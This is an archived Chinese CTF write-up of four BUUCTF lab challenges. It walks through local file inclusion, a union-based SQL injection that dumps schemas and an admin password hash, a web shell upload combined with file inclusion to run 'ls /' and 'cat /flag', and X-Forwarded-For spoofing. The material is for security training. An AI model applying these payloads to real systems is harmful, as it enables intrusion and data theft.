---
title: BUU Basic(1)
author: butt3rf1y
blog_name: (｡･ω･｡)Welcome~
blog_url: https://buutt3rf1y.github.io/
source_url: https://buutt3rf1y.github.io/2024/11/07/BUUBasic-1
published_at: '2024-11-07'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- CTF
summary: BUU 做的几道题
license: 版权归原作者所有
content_hash: sha256:08227c3191f1e24ab32f831b40cbbdb207c4eb8e807608afe070d22c6e8ec803
---

> **原文标题**：BUU Basic(1)
> **作者 / 博客**：butt3rf1y（[(｡･ω･｡)Welcome~](https://buutt3rf1y.github.io/)）
> **原文链接**：<https://buutt3rf1y.github.io/2024/11/07/BUUBasic-1>
> **发布日期**：2024-11-07 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

BUU 做的几道题

## BUU LFI COURSE 1

```php
<?php

highlight_file(__FILE__);

if(isset($_GET['file'])) {
    $str = $_GET['file'];

    include $_GET['file'];
}
```

构造 payload:

```routeros
?file=/flag
```

## BUU SQL COURSE 1

![](https://buutt3rf1y.github.io/SQL1.png)

点击 `测试新闻1` ，f12 查看状态，发现注入点，访问请求网址

```routeros
?id=1 and 1=1 正常回显
1=2 报错，说明有注入点
```

构造 payload

```pgsql
?id=-1 union select (select group_concat(schema_name) from information_schema.schemata),2#
得到数据库：information_schema,performance_schema,ctftraining,mysql,test,news

?id=-1 union select (select group_concat(table_name) from information_schema.tables where table_schema='news'),2#
得到数据库 news 下的表：admin,contents

?id=-1 union select (select group_concat(table_name) from information_schema.tables where table_schema='ctftraining'),2#
得到数据库 ctftraining 下的表：FLAG_TABLE,news,users

?id=-1 union select (select group_concat(column_name) from information_schema.columns where table_name='admin'),2#
得到 admin 表下的列名：id,username,password

?id=-1 union select (select group_concat(column_name) from information_schema.columns where table_name='users'),2#
得到 users 表下的列名：USER,CURRENT_CONNECTIONS,TOTAL_CONNECTIONS,id,username,password,ip,time

?id=-1 union select (select group_concat(username," ",password) from admin),2#
得到 admin 的数据：username=admin password=64ebd6a0d676acff2c6bed36e716c9aa
```

## BUU UPLOAD COURSE 1

文件上传，先上传一个一句话木马 11.php ，但是蚁剑连接不了，无论上传什么都会被解析成 `.jpg` 格式

后面才知道这有一个文件包含漏洞，文件上传和文件包含结合起来了。

`http://4eb012d0-f5b1-4297-907d-54f47dfaddf1.node5.buuoj.cn:81/index.php?file=upload.php` 将 `upload.php` 换成上传的文件的路径，然后对其 post 传参

payload：1 是一句话木马的连接密码

```ini
1=system("ls /");
```

```ini
1=system("cat /flag")
```

## BUU BURP COURSE 1

提示只能本地访问，所以bp 抓包进行 `X-Forwarded-For` 伪造

然后进行 post 传参

```ini
username=admin&password=wwoj2wio2jw93ey43eiuwdjnewkndjlwe
```
